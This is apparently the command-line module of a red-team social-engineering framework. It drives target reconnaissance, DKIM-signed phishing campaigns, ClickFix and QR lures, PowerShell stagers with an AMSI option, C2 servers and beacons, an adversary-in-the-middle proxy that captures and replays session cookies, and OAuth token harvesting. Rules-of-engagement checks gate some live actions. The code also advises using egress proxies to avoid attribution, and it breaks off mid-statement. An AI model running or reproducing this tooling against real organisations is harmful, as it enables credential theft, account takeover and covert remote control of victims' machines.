"""SEF command line interface.

Every consequential command takes `--scope <roe.json>`. Live sending
additionally requires `--authorization <ref>` copied from that file and
defaults to dry-run. There is no implicit authorization anywhere below.
"""
from __future__ import annotations

import argparse
import json
import os
import sys
from pathlib import Path
from typing import Any

from .db import Store
from .scope import Scope
from .util import ScopeError, log


def _j(obj: Any) -> None:
    # Write UTF-8 bytes directly: Windows consoles default to cp1252, which
    # cannot encode characters like '→' appearing in attack-path narratives.
    data = json.dumps(obj, indent=2, default=str, ensure_ascii=False).encode("utf-8")
    sys.stdout.buffer.write(data + b"\n")


def _scope(args) -> Scope:
    path = getattr(args, "scope", None)
    if not path:
        raise SystemExit("this command requires --scope <roe.json>")
    return Scope.load(path)


def _store(args) -> Store:
    return Store(getattr(args, "db", None))


def _engagement(store: Store, name: str) -> dict:
    eng = store.engagement(name)
    if not eng:
        raise SystemExit(f"engagement '{name}' not found; run `segf --scope <roe.json> engage-create`")
    return eng


# --------------------------------------------------------------------------- engage / scope
def cmd_scope_show(args) -> int:
    scope = _scope(args)
    _j(scope.summary())
    return 0


def cmd_engage_create(args) -> int:
    scope = _scope(args)
    store = _store(args)
    eid = store.create_engagement(scope)
    store.event("INFO", "cli", "engagement registered", {"engagement": scope.engagement})
    _j({"engagement_id": eid, **scope.summary()})
    return 0


def cmd_engage_list(args) -> int:
    _j(_store(args).engagements())
    return 0


# --------------------------------------------------------------------------- recon
def cmd_recon_dns(args) -> int:
    from .recon.collect import dns_inventory
    scope = _scope(args)
    inv = dns_inventory(args.domain, scope)
    if args.out:
        Path(args.out).write_text(json.dumps(inv, indent=2, default=str), encoding="utf-8")
        print(f"wrote {args.out}")
    else:
        _j(inv)
    return 0


def cmd_recon_subdomains(args) -> int:
    from .recon.collect import subdomains_crtsh
    scope = _scope(args)
    names = subdomains_crtsh(args.domain, scope)
    store = _store(args)
    eng = store.engagement(scope.engagement)
    if eng:
        for n in names:
            store.add_asset(int(eng["id"]), "host", n)
    _j({"domain": args.domain, "count": len(names), "subdomains": names})
    return 0


def cmd_recon_scrape(args) -> int:
    from .recon.collect import scrape_site
    scope = _scope(args)
    result = scrape_site(args.url, scope, max_pages=args.max_pages)
    store = _store(args)
    eng = store.engagement(scope.engagement)
    imported = 0
    if eng:
        for email in result["emails"]:
            store.upsert_person(int(eng["id"]), email, source="web")
            imported += 1
    _j({**result, "imported": imported})
    return 0


def cmd_recon_github(args) -> int:
    import os
    from .recon.collect import github_commit_emails, github_org
    scope = _scope(args)
    token = os.environ.get("GITHUB_TOKEN") or None
    org_data = github_org(args.org, scope, token=token)
    store = _store(args)
    eng = store.engagement(scope.engagement)
    imported = 0
    commit_people: dict[str, str] = {}
    if eng:
        for m in org_data.get("public_members", []):
            email = (m.get("email") or "").strip().lower()
            if email and scope.in_scope_host(email.rsplit("@", 1)[-1]):
                store.upsert_person(int(eng["id"]), email, name=m.get("name", ""),
                                    source="github", meta={"login": m["login"]})
                imported += 1
        for repo in org_data.get("repos", []):
            if repo.get("name"):
                for c in github_commit_emails(args.org, repo["name"], token):
                    email = (c.get("email") or "").lower()
                    if email and scope.in_scope_host(email.rsplit("@", 1)[-1]):
                        commit_people[email] = c.get("name", "")
        for email, name in commit_people.items():
            store.upsert_person(int(eng["id"]), email, name=name, source="github_commit")
            imported += 1
    _j({"org": org_data.get("org"), "imported": imported, "commit_emails": sorted(commit_people)})
    return 0


def cmd_recon_import_csv(args) -> int:
    from .recon.collect import people_from_csv
    from .recon.graph import rank
    scope = _scope(args)
    store = _store(args)
    eng = _engagement(store, scope.engagement)
    rows = people_from_csv(args.csv)
    imported = 0
    for r in rows:
        scope.check_email(r["email"])
        meta = {}
        if r.get("manager"):
            meta["manager"] = r["manager"]
        store.upsert_person(int(eng["id"]), r["email"], name=r.get("name", ""),
                            title=r.get("title", ""), dept=r.get("dept", ""),
                            seniority=r.get("seniority", 0), source=r.get("source", "hr_export"),
                            meta=meta or None)
        imported += 1
    people = store.people(int(eng["id"]))
    for s in rank(people):
        store.upsert_person(int(eng["id"]), s.email, score=round(s.total, 1))
    _j({"imported": imported, "total_people": len(store.people(int(eng["id"])))})
    return 0


def cmd_recon_verify(args) -> int:
    from .recon.emailintel import detect_catch_all, verify_batch
    scope = _scope(args)
    if args.catchall is not None:
        _j({d: detect_catch_all(d, scope) for d in args.catchall})
        return 0
    emails = list(args.emails or [])
    if args.file:
        emails += [ln.strip() for ln in Path(args.file).read_text(encoding="utf-8").splitlines() if "@" in ln]
    if not emails:
        raise SystemExit("supply emails or --file")
    result = verify_batch(emails, scope, per_minute=args.per_minute, max_probes=args.max_probes)
    _j(result)
    return 0


def cmd_recon_pattern(args) -> int:
    from .recon.emailintel import discover_pattern
    scope = _scope(args)
    seeds = []
    for item in args.names or []:
        parts = item.replace(",", " ").split()
        if len(parts) >= 2:
            seeds.append((parts[0], parts[-1]))
    result = discover_pattern(args.domain, scope, seeds, known=list(args.known or []),
                              max_candidates=args.max_candidates)
    _j(result)
    return 0


def cmd_score(args) -> int:
    from .recon.graph import attack_path, build_edges, rank
    scope = _scope(args)
    store = _store(args)
    eng = _engagement(store, scope.engagement)
    people = store.people(int(eng["id"]))
    scores = rank(people)
    for s in scores:
        store.upsert_person(int(eng["id"]), s.email, score=round(s.total, 1))
    edges = build_edges(store.people(int(eng["id"])))
    paths = attack_path(store.people(int(eng["id"])), scores, edges)
    out = {"ranked": [s.as_dict() for s in scores[: args.top]], "attack_paths": paths}
    if args.out:
        Path(args.out).write_text(json.dumps(out, indent=2, default=str), encoding="utf-8")
        print(f"wrote {args.out}")
    else:
        _j(out)
    return 0


# --------------------------------------------------------------------------- pretext
def cmd_pretext_list(args) -> int:
    from .pretext.engine import Library
    lib = Library()
    rows = [{"id": p["id"], "name": p["name"], "channel": p["channel"],
             "objective": p.get("objective", ""), "urgency": p.get("urgency", "")}
            for p in (lib.by_channel(args.channel) if args.channel else lib.pretexts.values())]
    _j(rows)
    return 0


def cmd_pretext_show(args) -> int:
    from .pretext.engine import Library
    _j(Library().get(args.id))
    return 0


def cmd_pretext_preview(args) -> int:
    from .pretext.engine import Library, preview, render_vishing
    lib = Library()
    pretext = lib.get(args.id)
    if pretext["channel"] == "voice":
        person = {"name": args.person_name or "Jordan Ellis", "email": args.person_email or "jordan.ellis@example.invalid"}
        _j(render_vishing(args.id, person, company=args.company, sender_domain=args.sender_domain))
        return 0
    draft = preview(lib, args.id, company=args.company, sender_domain=args.sender_domain)
    if args.out_dir:
        d = Path(args.out_dir)
        d.mkdir(parents=True, exist_ok=True)
        (d / "preview.html").write_text(draft.html, encoding="utf-8")
        (d / "preview.txt").write_text(f"Subject: {draft.subject}\n\n{draft.text}\n", encoding="utf-8")
        print(f"wrote {d / 'preview.html'}")
    else:
        _j(draft.as_dict())
    return 0


def cmd_pretext_lint(args) -> int:
    from .pretext.engine import lint_text
    if args.file:
        text = Path(args.file).read_text(encoding="utf-8")
        subject, _, body = text.partition("\n")
        _j(lint_text(subject, body))
    else:
        _j(lint_text(args.subject or "", args.body or ""))
    return 0


# --------------------------------------------------------------------------- campaigns
def cmd_campaign_create(args) -> int:
    scope = _scope(args)
    store = _store(args)
    eng = _engagement(store, scope.engagement)
    cid = store.create_campaign(int(eng["id"]), args.name, args.pretext, landing_base=args.landing_base or "")
    _j({"campaign_id": cid, "name": args.name, "pretext": args.pretext})
    return 0


def cmd_campaign_list(args) -> int:
    scope = _scope(args)
    store = _store(args)
    eng = _engagement(store, scope.engagement)
    _j(store.campaigns(int(eng["id"])))
    return 0


def cmd_campaign_targets(args) -> int:
    from .phish.sender import build_drafts
    scope = _scope(args)
    store = _store(args)
    drafts = build_drafts(store, scope, args.name, base_url=args.base_url,
                          limit=args.limit, min_score=args.min_score, mint=False)
    _j([{"email": d["person"]["email"], "name": d["person"].get("name", ""), "token": d["token"],
         "subject": d["draft"].subject, "variant": d["draft"].variant,
         "lint": d["draft"].lint, "link": d["draft"].link} for d in drafts])
    return 0


def cmd_phish_preview(args) -> int:
    from .phish.sender import preview_campaign
    scope = _scope(args)
    store = _store(args)
    written = preview_campaign(store, scope, args.name, base_url=args.base_url,
                                 out_dir=args.out_dir, limit=args.limit,
                               sender_domain=getattr(args, "sender_domain", "") or None)
    print("\n".join(str(p) for p in written))
    return 0


def cmd_mail_check(args) -> int:
    from .net.mailcheck import check_sender_domain
    _j(check_sender_domain(args.domain, selector=args.selector or "",
                           dkim_domain=args.dkim_domain or ""))
    return 0


def cmd_phish_send(args) -> int:
    from .net.dkim import DKIMSigner
    from .net.smtp import SmtpConfig
    from .phish.sender import send_campaign
    scope = _scope(args)
    if getattr(args, "live", False):
        _warn_direct_egress("live mail delivery (SMTP relay connections and Received headers)")
    store = _store(args)
    smtp_password = args.smtp_password or ""
    if getattr(args, "smtp_password_env", ""):
        smtp_password = os.environ.get(args.smtp_password_env, "")
        if not smtp_password:
            raise SystemExit(f"environment variable {args.smtp_password_env} is not set")
    smtp_cfg = {
        "host": args.smtp_host, "port": args.smtp_port, "user": args.smtp_user or "",
        "password": smtp_password, "security": args.smtp_security,
        "helo": args.helo or "",
    }
    # DKIM d= defaults to the sender/From domain so DMARC alignment holds.
    dkim_domain = (args.dkim_domain or getattr(args, "sender_domain", "") or ""
                   or ((args.mail_from or "").rsplit("@", 1)[-1] if args.mail_from else ""))
    dkim = None
    if args.dkim_key:
        pem = Path(args.dkim_key).read_bytes()
        dkim = DKIMSigner(domain=dkim_domain, selector=args.dkim_selector, private_key_pem=pem)
    result = send_campaign(
        store, scope, args.name, smtp=SmtpConfig.from_dict(smtp_cfg),
        authorization=args.authorization or "", base_url=args.base_url, dkim=dkim,
        dry_run=not args.live, limit=args.limit,
        mail_from=args.mail_from or None, reply_to=args.reply_to or "",
        sender_domain=getattr(args, "sender_domain", "") or None,
        direct_mx=bool(getattr(args, "direct_mx", False)),
        strict_mail=bool(getattr(args, "strict_mail", False)),
    )
    _j(result)
    return 0


def cmd_phish_links(args) -> int:
    from .phish.sender import export_links
    scope = _scope(args)
    store = _store(args)
    eng = _engagement(store, scope.engagement)
    p = export_links(store, args.name, args.base_url, args.out, engagement_id=int(eng["id"]))
    print(f"wrote {p}")
    return 0


# --------------------------------------------------------------------------- landing / aitm
def cmd_landing_serve(args) -> int:
    from .phish.landing import Landing, LandingConfig
    _warn_direct_egress("landing server (run behind the VPS/Caddy, not from a personal connection)")
    store = _store(args)
    engagement_name = getattr(args, "engagement", "") or ""
    if getattr(args, "scope", None):
        # With a scope supplied, startup is window-gated and the engagement
        # defaults to the RoE (no cross-engagement campaign ambiguity).
        _scope_obj = _scope(args)
        _scope_obj.check_window()
        engagement_name = engagement_name or _scope_obj.engagement
    certfile, keyfile = args.cert or "", args.key or ""
    if certfile.startswith("auto:"):
        from .infra.acme import resolve_cert
        certfile, keyfile = resolve_cert(certfile)
    cfg = LandingConfig(
        campaign=args.campaign, engagement=engagement_name,
        host=args.host, port=args.port,
        external_base=args.base_url or "", brand=args.brand, product=args.product,
        theme=args.theme, mode=args.mode, redirect_after=args.redirect_after or "",
        education_url=args.education_url or "", accent=args.accent,
        certfile=certfile, keyfile=keyfile,
        trust_proxy=bool(getattr(args, "trust_proxy", False)),
        block_scanners=bool(getattr(args, "block_scanners", False)),
        idp=getattr(args, "idp", "generic") or "generic",
        clickfix_command=getattr(args, "clickfix_command", "") or "",
        clickfix_os=getattr(args, "clickfix_os", "windows") or "windows",
        bitb_url=getattr(args, "bitb_url", "") or "",
        idp_base=getattr(args, "idp_base", "") or "",
        document={"name": args.doc_name, "title": args.doc_title,
                  "intro": args.doc_intro, "body": args.doc_body, "owner": args.doc_owner},
    )
    landing = Landing(store, cfg)
    log().info("landing", f"serving campaign {args.campaign}", base=landing.server.base_url)
    print(f"landing listening on {landing.server.base_url} campaign={args.campaign}", file=sys.stderr)
    try:
        landing.serve_forever()
    except KeyboardInterrupt:
        pass
    return 0


def cmd_aitm_cert(args) -> int:
    from .aitm.proxy import ensure_cert
    cert, key = ensure_cert(args.host, args.out_dir, days=args.days)
    _j({"cert": cert, "key": key})
    return 0


def cmd_aitm_serve(args) -> int:
    from .aitm.proxy import Proxy, ProxyConfig, ensure_cert, parse_host_map
    # Fail closed: no RoE scope or no matching authorization => no proxy.
    scope = _scope(args)
    scope.check_live_authorization(args.authorization or "")
    scope.check_window()
    _warn_direct_egress("AiTM proxy (victim traffic egresses via this host unless --egress-proxy is set)")
    upstream_host = urllib_host(args.upstream)
    if not upstream_host:
        raise SystemExit("--upstream must include a hostname")
    scope.check_host(upstream_host)
    host_map = parse_host_map(getattr(args, "upstream_map", "") or "")
    for mapped_upstream in host_map.values():
        mapped_host = urllib_host(mapped_upstream)
        if not mapped_host:
            raise SystemExit(f"--upstream-map entry has no hostname: {mapped_upstream!r}")
        scope.check_host(mapped_host)
    certfile, keyfile = args.cert or "", args.key or ""
    if certfile.startswith("auto:"):
        from .infra.acme import resolve_cert
        certfile, keyfile = resolve_cert(certfile)
    if args.gen_cert:
        pub_hosts = sorted(host_map) + [urllib_host(args.public_base) or "localhost"]
        certfile, keyfile = ensure_cert(pub_hosts, args.gen_cert)
    phishlet = None
    if getattr(args, "phishlet", ""):
        from .aitm.phishlets import load_phishlet
        phishlet = load_phishlet(args.phishlet)
    from .util import resolve_egress_proxy as _resolve_egress
    egress_template = getattr(args, "egress_proxy", "") or os.environ.get("SEGF_EGRESS_PROXY", "")
    egress_proxy, _egress_session = _resolve_egress(egress_template)
    store = _store(args)
    cfg = ProxyConfig(upstream=args.upstream, public_base=args.public_base,
                      listen_host=args.host, listen_port=args.port,
                      engagement=args.engagement or "", campaign=args.campaign or "",
                      certfile=certfile, keyfile=keyfile,
                      upstream_verify=not args.no_verify_upstream,
                      host_map=host_map,
                      trust_proxy=bool(getattr(args, "trust_proxy", False)),
                      behind_proxy=bool(getattr(args, "behind_proxy", False)),
                      phishlet=phishlet, egress_proxy=egress_proxy)
    proxy = Proxy(cfg, store)
    print(f"aitm proxy http://{args.host}:{args.port} -> {args.upstream}", file=sys.stderr)
    try:
        proxy.serve_forever()
    except KeyboardInterrupt:
        pass
    return 0


def urllib_host(url: str) -> str:
    import urllib.parse
    return urllib.parse.urlsplit(url).hostname or ""


def cmd_aitm_replay(args) -> int:
    """Rebuild cookie jars from stored captures and test session validity."""
    from .aitm.proxy import Proxy, ProxyConfig
    store = _store(args)
    if getattr(args, "authorization", "") or getattr(args, "scope", None):
        # Replaying a captured session against the live IdP is a consequential
        # action: require the RoE + matching authorization + open window.
        scope = _scope(args)
        scope.check_live_authorization(getattr(args, "authorization", "") or "")
        scope.check_window()
    from .util import resolve_egress_proxy as _resolve_egress

    egress_template = getattr(args, "egress_proxy", "") or os.environ.get("SEGF_EGRESS_PROXY", "")
    egress_proxy, _sess = _resolve_egress(egress_template)
    cfg = ProxyConfig(upstream=args.upstream, public_base=args.public_base,
                      engagement=args.engagement or "", campaign=args.campaign or "",
                      egress_proxy=egress_proxy)
    proxy = Proxy(cfg, store)
    # Rebuild jars from campaign-filtered captures in chronological order so
    # the LATEST capture per IP wins (never another engagement's jar).
    if args.campaign:
        eng_id = proxy.engagement_id or None
        camp = store.campaign(args.campaign, eng_id)
        if not camp:
            raise SystemExit(f"campaign '{args.campaign}' not found")
        caps = store.captures(int(camp["id"]))  # ascending by id
    else:
        caps = list(reversed(store.captures()))  # DESC(500) -> chronological
    for cap in caps:
        if cap["kind"] != "aitm_cookies":
            continue
        data = json.loads(cap["data"] or "{}")
        cookies = data.get("cookies") or {}
        if isinstance(cookies, dict):
            # Empty dicts are tombstones (jar cleared): honour them.
            jar_key = cap.get("token") or data.get("jar") or cap["remote_ip"]
            proxy.jars[jar_key] = dict(cookies)
    if args.ip:
        _j(proxy.replay_report(args.ip))
    else:
        _j({ip: proxy.replay(ip) for ip in sorted(proxy.jars)})
    return 0


# --------------------------------------------------------------------------- C2
def cmd_c2_serve(args) -> int:
    from .c2.protocol import psk_from
    from .c2.server import C2
    _warn_direct_egress("C2 listener (beacon source IPs terminate here; run behind the VPS/Caddy)")
    store = _store(args)
    certfile, keyfile = args.cert or "", args.key or ""
    if certfile.startswith("auto:"):
        from .infra.acme import resolve_cert
        certfile, keyfile = resolve_cert(certfile)
    c2 = C2(store, psk_from(args.psk), engagement=args.engagement or "",
            interval=args.interval, host=args.host, port=args.port,
            certfile=certfile, keyfile=keyfile,
            trust_proxy=bool(getattr(args, "trust_proxy", False)))
    print(f"c2 listening on {args.host}:{args.port}", file=sys.stderr)
    try:
        c2.serve_forever()
    except KeyboardInterrupt:
        pass
    return 0


def cmd_c2_dns_serve(args) -> int:
    from .c2.dnschannel import serve
    from .c2.protocol import psk_from
    from .c2.server import C2
    store = _store(args)
    c2 = C2(store, psk_from(args.psk), engagement=args.engagement or "", interval=args.interval)
    try:
        serve(store, c2, args.bind, args.port, zone=getattr(args, "zone", "") or "")
    except KeyboardInterrupt:
        pass
    except PermissionError:
        print("binding udp/53 requires root/administrator", file=sys.stderr)
        return 1
    return 0


def cmd_c2_sessions(args) -> int:
    from .c2.server import show_sessions
    print(show_sessions(_store(args)))
    return 0


def cmd_c2_task(args) -> int:
    from .c2.server import add_task
    store = _store(args)
    if args.file and args.cmd:
        raise SystemExit("c2 task: pass a command OR --file, not both")
    if not args.file and not args.cmd:
        raise SystemExit("c2 task: a command argument or --file is required")
    if args.file:
        for line in Path(args.file).read_text(encoding="utf-8").splitlines():
            line = line.strip()
            if line:
                print(f"task {add_task(store, args.session, line)}: {line}")
    else:
        print(f"task {add_task(store, args.session, args.cmd)} queued")
    return 0


def cmd_c2_tasks(args) -> int:
    from .c2.server import show_tasks
    print(show_tasks(_store(args), args.session))
    return 0


def cmd_beacon(args) -> int:
    from .c2.beacon import Beacon
    from .c2.protocol import psk_from
    import time as _time
    b = Beacon(url=args.url, psk=psk_from(args.psk), interval=args.interval, jitter=args.jitter,
               dns_zone=args.dns_zone or "", dns_server=args.dns_server or None,
               proxy=args.proxy or "", kill_date=(_time.time() + args.kill_hours * 3600) if args.kill_hours else None,
               state_path=args.state or None, insecure=args.insecure)
    if args.once:
        b.register()
        _j(b.beacon_once())
        return 0
    b.run()
    return 0


def cmd_beacon_ps(args) -> int:
    from .c2.protocol import psk_from
    from .c2.psbeacon import write_ps_beacon
    psk = os.environ.get(args.psk_env, "") if getattr(args, "psk_env", "") else args.psk
    if not psk:
        raise SystemExit(f"environment variable {args.psk_env} is not set")
    kill_hours = args.kill_hours
    out = write_ps_beacon(args.out, args.url, psk_from(psk), interval=args.interval,
                          jitter=args.jitter, kill_hours=kill_hours,
                          state_path=args.state or "")
    _j({"beacon_ps1": str(out), "url": args.url, "interval": args.interval})
    return 0


# --------------------------------------------------------------------------- lures / dkim / infra
def cmd_lures_build(args) -> int:
    from .lures.gen import build_bundle
    beacon_psk = None
    if getattr(args, "psk_env", ""):
        beacon_psk = os.environ.get(args.psk_env, "")
        if not beacon_psk:
            raise SystemExit(f"environment variable {args.psk_env} is not set")
    elif getattr(args, "psk", ""):
        beacon_psk = args.psk
    result = build_bundle(args.out_dir, stager_url=args.stager_url, host=args.host,
                          decoy_title=args.title, beacon_psk=beacon_psk,
                          c2_url=getattr(args, "c2_url", "") or None,
                          html_smuggle=bool(getattr(args, "html_smuggle", False)),
                          clickfix_command=getattr(args, "clickfix_command", "") or "",
                          quish_url=getattr(args, "quish_url", "") or "")
    _j(result)
    return 0


def cmd_lures_clickfix(args) -> int:
    from .lures.gen import build_clickfix
    p = build_clickfix(args.out, args.command, os_name=getattr(args, "os", "windows"),
                       title=getattr(args, "title", "") or "Security verification")
    _j({"clickfix": str(p), "os": getattr(args, "os", "windows")})
    return 0


def cmd_lures_quish(args) -> int:
    from .lures.gen import build_quish_html, build_quish_pdf
    fmt = getattr(args, "format", "pdf") or "pdf"
    fn = build_quish_html if fmt == "html" else build_quish_pdf
    p = fn(args.out, args.url, title=getattr(args, "title", "") or "Shared document")
    _j({"quish": str(p), "format": fmt, "url": args.url})
    return 0


def cmd_lures_serve(args) -> int:
    from .lures.gen import serve_dir
    try:
        serve_dir(args.dir, host=args.host, port=args.port)
    except KeyboardInterrupt:
        pass
    return 0


def cmd_lures_stager(args) -> int:
    from .lures.gen import stager_ps1, stager_vbs
    print(stager_vbs(args.url) if args.vbs else stager_ps1(args.url, amsi=args.amsi))
    return 0


def cmd_dkim_genkey(args) -> int:
    from .net.dkim import generate_keypair
    pem, record = generate_keypair(bits=args.bits)
    if args.out:
        Path(args.out).write_text(pem.decode(), encoding="utf-8")
        print(f"wrote {args.out}", file=sys.stderr)
    _j({"selector": args.selector, "domain": args.domain,
        "txt_name": f"{args.selector}._domainkey.{args.domain}",
        "txt_value": record,
        "private_key_pem": pem.decode() if not args.out else "(written to --out)"})
    return 0


def cmd_infra_plan(args) -> int:
    from .infra.provision import make_plan
    scope = None
    if args.scope:
        scope = _scope(args)
    plan = make_plan(args.domain, host_ip=args.ip or "", selector=args.selector, scope=scope)
    files = plan.write_all(args.out_dir, landing_domain=args.landing_domain or "",
                           aitm_domain=args.aitm_domain or "", c2_domain=args.c2_domain or "",
                           email=args.email or "")
    _j({"domain": args.domain, "files": files, "dns_records": plan.dns_zone()})
    return 0


def cmd_infra_health(args) -> int:
    from .infra.provision import health_report
    _j(health_report(args.domain, landing_domain=args.landing_domain or "",
                     c2_domain=args.c2_domain or "", landing_port=args.landing_port,
                     c2_port=args.c2_port,
                     min_age_days=int(getattr(args, "min_age_days", 0) or 0)))
    return 0


def cmd_infra_certify(args) -> int:
    from .infra.acme import obtain_cert
    _j(obtain_cert(args.domain, args.email or "", method=args.method,
                   dns_plugin=args.dns_plugin or ""))
    return 0


def cmd_infra_deploy(args) -> int:
    from .infra.provision import make_plan, write_deploy
    scope = _scope(args) if args.scope else None
    plan = make_plan(args.domain, host_ip=args.ip or "", selector=args.selector, scope=scope)
    files = write_deploy(plan, args.out_dir, landing_domain=args.landing_domain or "",
                         aitm_domain=args.aitm_domain or "", c2_domain=args.c2_domain or "",
                         email=args.email or "", campaign=args.campaign or "",
                         upstream=args.upstream or "")
    _j({"domain": args.domain, "files": files})
    return 0


# --------------------------------------------------------------------------- oauth / devicecode / tokenops
def _warn_direct_egress(what: str) -> None:
    """Identity-separation reminder: without an egress proxy/VPS, live traffic
    originates from THIS host's IP and is attributable to it."""
    if not os.environ.get("SEGF_EGRESS_PROXY", ""):
        print(f"warning: {what} will originate from this host's IP (no SEGF_EGRESS_PROXY set). "
              "Run live actions from the operator VPS and/or configure a residential egress proxy "
              "if operator-IP attribution matters.", file=sys.stderr)


def _oauth_provider(args):
    from .identity.providers import make_provider
    return make_provider(getattr(args, "provider", "microsoft") or "microsoft",
                         tenant=getattr(args, "tenant", "common") or "common",
                         domain=getattr(args, "okta_domain", "") or "",
                         base_url=getattr(args, "endpoint_base", "") or "")


def _secret_from_env(env_name: str) -> str:
    return os.environ.get(env_name, "") if env_name else ""


def _token_summary(row: dict) -> dict:
    from .util import redact_secret
    return {
        "id": row["id"], "provider": row.get("provider", ""), "kind": row.get("kind", ""),
        "status": row.get("status", ""), "client_id": row.get("client_id", ""),
        "tenant": row.get("tenant", ""), "scopes": row.get("scopes", ""),
        "target_token": row.get("target_token", ""), "person_id": row.get("person_id"),
        "user_code": row.get("user_code", ""), "expires_at": row.get("expires_at"),
        "created_at": row.get("created_at"), "updated_at": row.get("updated_at"),
        "access": redact_secret(row.get("access_token") or ""),
        "refresh": redact_secret(row.get("refresh_token") or ""),
    }


def _load_token_row(args, token_id: int) -> dict:
    row = _store(args).token_record(token_id)
    if not row:
        raise SystemExit(f"oauth token row {token_id} not found")
    return row


def _parse_sets(items: list[str]) -> dict:
    out: dict[str, Any] = {}
    for item in items or []:
        if "=" not in item:
            raise SystemExit(f"--set expects key=value, got {item!r}")
        key, raw = item.split("=", 1)
        try:
            value = json.loads(raw)
        except Exception:
            value = raw
        out[key.strip()] = value
    return out


def cmd_oauth_presets(args) -> int:
    from .identity.providers import DEFAULT_SCOPES, MICROSOFT_PRESETS
    _j({"microsoft_presets": MICROSOFT_PRESETS, "default_scopes": DEFAULT_SCOPES,
        "notes": [
            "Register your own multi-tenant app for consent/device flows: segf oauth app-manifest",
            "Google device flow needs a 'TVs and limited input devices' OAuth client (client_secret via env).",
            "Okta device flow needs a native app with Device Authorization + Refresh Token grants."]})
    return 0


def cmd_oauth_app_manifest(args) -> int:
    from .identity.providers import generate_app_manifest
    manifest = generate_app_manifest(args.name or "SEF TokenOps",
                                     redirect_uri=args.redirect_uri or "")
    if args.out:
        Path(args.out).write_text(json.dumps(manifest, indent=2), encoding="utf-8")
        print(f"wrote {args.out}", file=sys.stderr)
    _j(manifest)
    return 0


def cmd_oauth_consent_link(args) -> int:
    from .identity.consent import create_consent_flow
    from .identity.providers import DEFAULT_SCOPES
    provider = _oauth_provider(args)
    scopes = list(getattr(args, "scope", []) or []) or DEFAULT_SCOPES.get(f"{provider.name}-consent") or DEFAULT_SCOPES["microsoft-consent"]
    store = _store(args)
    engagement_id, campaign_id, person_id, target_token = 0, None, None, ""
    if getattr(args, "target_token", ""):
        scope = _scope(args)
        target = store.target_by_token(args.target_token)
        if not target:
            raise SystemExit("unknown --target-token")
        engagement_id = int(target["engagement_id"])
        campaign_id = int(target["campaign_id"])
        person_id = int(target["person_id"])
        target_token = args.target_token
    elif getattr(args, "campaign", ""):
        scope = _scope(args)
        eng = _engagement(store, scope.engagement)
        camp = store.campaign(args.campaign, int(eng["id"]))
        if not camp:
            raise SystemExit(f"campaign '{args.campaign}' not found")
        engagement_id, campaign_id = int(eng["id"]), int(camp["id"])
    redirect_uri = getattr(args, "redirect_uri", "") or ""
    if not redirect_uri:
        base = (getattr(args, "callback_base", "") or "").rstrip("/")
        if not base:
            raise SystemExit("--redirect-uri or --callback-base (used as <base>/oauth/callback) is required")
        redirect_uri = f"{base}/oauth/callback"
    flow = create_consent_flow(store, engagement_id, provider, client_id=args.client_id,
                               redirect_uri=redirect_uri, scopes=scopes,
                               login_hint=getattr(args, "login_hint", "") or "",
                               campaign_id=campaign_id, person_id=person_id,
                               target_token=target_token,
                               endpoint_base=getattr(args, "endpoint_base", "") or "")
    _j(flow)
    return 0


def cmd_oauth_consent_redeem(args) -> int:
    from .identity.consent import redeem_consent_code
    from .identity.providers import exchange_auth_code
    from .util import redact_secret
    scope = _scope(args)
    scope.check_live_authorization(getattr(args, "authorization", "") or "")
    scope.check_window()
    store = _store(args)
    secret = _secret_from_env(getattr(args, "client_secret_env", "") or "SEGF_OAUTH_CLIENT_SECRET")
    if getattr(args, "flow_id", None):
        row = _load_token_row(args, int(args.flow_id))
        _j(redeem_consent_code(store, row, args.code, client_secret=secret,
                               proxies=getattr(args, "egress_proxy", "") or "",
                               endpoint_base=getattr(args, "endpoint_base", "") or ""))
        return 0
    if not getattr(args, "code_verifier", ""):
        raise SystemExit("manual redeem needs --code-verifier (from consent-link) or --flow-id")
    provider = _oauth_provider(args)
    scopes = list(getattr(args, "scope", []) or []) or None
    token = exchange_auth_code(provider, args.client_id, args.code, args.redirect_uri,
                               code_verifier=args.code_verifier, client_secret=secret,
                               scopes=scopes, proxies=getattr(args, "egress_proxy", "") or "")
    claims = token.get("claims") or {}
    # Persist the grant against the engagement (codes are single-use — never
    # exchange and discard). --campaign optionally binds it to a campaign.
    eng = store.engagement(scope.engagement)
    token_id = 0
    campaign_id = None
    if getattr(args, "campaign", "") and eng:
        camp = store.campaign(args.campaign, int(eng["id"]))
        campaign_id = int(camp["id"]) if camp else None
    if eng:
        token_id = store.add_token_record(
            int(eng["id"]), provider.name, "consent",
            campaign_id=campaign_id, client_id=args.client_id, tenant=provider.tenant,
            scopes=token.get("scopes", ""), status="complete",
            access_token=token.get("access_token", ""), refresh_token=token.get("refresh_token", ""),
            id_token=token.get("id_token", ""), token_type=token.get("token_type", "Bearer"),
            expires_at=token.get("expires_at"),
            meta={"claims_email": claims.get("email") or claims.get("upn") or ""})
        if campaign_id:
            store.add_capture(campaign_id, "oauth_token",
                              {"provider": provider.name, "kind": "consent", "flow_id": token_id,
                               "scopes": token.get("scopes", ""), "expires_at": token.get("expires_at"),
                               "access_token": token.get("access_token", ""),
                               "refresh_token": token.get("refresh_token", ""),
                               "id_token": token.get("id_token", ""),
                               "claims_email": claims.get("email") or claims.get("upn") or ""})
    _j({"status": "complete", "token_id": token_id, "provider": provider.name,
        "scopes": token.get("scopes", ""), "expires_at": token.get("expires_at"),
        "claims_email": claims.get("email") or claims.get("upn") or "",
        "access": redact_secret(token.get("access_token", "")),
        "refresh": redact_secret(token.get("refresh_token", ""))})
    return 0


def cmd_oauth_tokens(args) -> int:
    scope = _scope(args)
    store = _store(args)
    eng = _engagement(store, scope.engagement)
    camp_id = None
    if getattr(args, "campaign", ""):
        camp = store.campaign(args.campaign, int(eng["id"]))
        if not camp:
            raise SystemExit(f"campaign '{args.campaign}' not found")
        camp_id = int(camp["id"])
    rows = store.tokens(int(eng["id"]), camp_id)
    _j([_token_summary(r) for r in rows])
    return 0


def cmd_oauth_refresh(args) -> int:
    from .identity.device import provider_for_row
    from .identity.providers import exchange_refresh
    from .util import redact_secret
    scope = _scope(args)
    scope.check_live_authorization(args.authorization or "")
    scope.check_window()
    store = _store(args)
    row = _load_token_row(args, int(args.token_id))
    if not row.get("refresh_token"):
        raise SystemExit("token row has no refresh token")
    provider = provider_for_row(row, getattr(args, "endpoint_base", "") or "")
    secret = _secret_from_env(getattr(args, "client_secret_env", "") or "SEGF_OAUTH_CLIENT_SECRET")
    token = exchange_refresh(provider, row.get("client_id") or "", row["refresh_token"],
                             client_secret=secret, proxies=getattr(args, "egress_proxy", "") or "")
    store.update_token_record(int(row["id"]), access_token=token.get("access_token", ""),
